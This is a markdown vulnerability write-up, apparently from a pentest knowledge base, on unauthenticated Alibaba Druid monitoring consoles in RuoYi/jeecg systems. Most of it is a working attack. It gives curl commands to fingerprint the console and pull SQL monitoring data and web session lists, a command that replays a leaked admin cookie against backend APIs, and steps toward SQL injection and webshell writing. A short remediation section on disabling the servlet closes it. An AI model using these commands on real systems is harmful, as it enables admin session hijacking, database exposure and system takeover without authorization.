---
title: Druid monitoring unauthenticated → session leak / admin takeover (essential for RuoYi-based systems)
cve: none (configuration flaw)
severity: critical
cvss: 9.0
product: Alibaba Druid connection pool monitoring (RuoYi/jeecg etc.)
versions: any
ports: 80, 443, 8080
keywords: druid, monitoring, session, unauthenticated, RuoYi, jeecg
entry: /druid/index.html  /druid/websession.html
verified: false
sources: compiled from public sources (configuration flaw category)
---

## Fingerprint

```
GET /druid/index.html        → 200 (Druid console)
GET /druid/websession.html   → session list
GET /prod-api/druid/index.html → reachable even behind the gateway
```

## Prerequisites

- Druid StatViewServlet is exposed and has no account set (or weak credentials).

## PoC

```bash
# 1) Access the console
curl -s -o /dev/null -w '%{http_code}\n' 'https://target/druid/index.html'

# 2) Pull SQL monitoring (contains real SQL and DB connection strings)
curl -s 'https://target/druid/sql.json' | head -c 300

# 3) Pull web sessions (session id + user)
curl -s 'https://target/druid/websession.json' | head -c 500
# Verdict: returning sessionId/principal = admin session obtainable
```

```bash
# 4) Use the leaked session to access the backend directly
curl -s 'https://target/api/user/info' -H 'Cookie: ADMIN-TOKEN=<leaked value>' | head -c 200
```

## Exploitation steps

1. First check that `index.html` returns 200;
2. Read `websession.json` to obtain an admin session (faster than brute forcing);
3. Use that Cookie to call backend APIs for verification;
4. At the same time read `sql.json` to obtain the DB schema, paving the way for SQL injection / webshell writing;
5. Evidence: the principal from websession (masked) + backend API returning 200.

## Remediation and mitigation

- Disable StatViewServlet or add an account + IP allowlist; `druid.stat-view-servlet.enabled=false`;
- Block `/druid/*` at the gateway layer.

## References

- Druid official configuration docs; RuoYi security hardening notes.
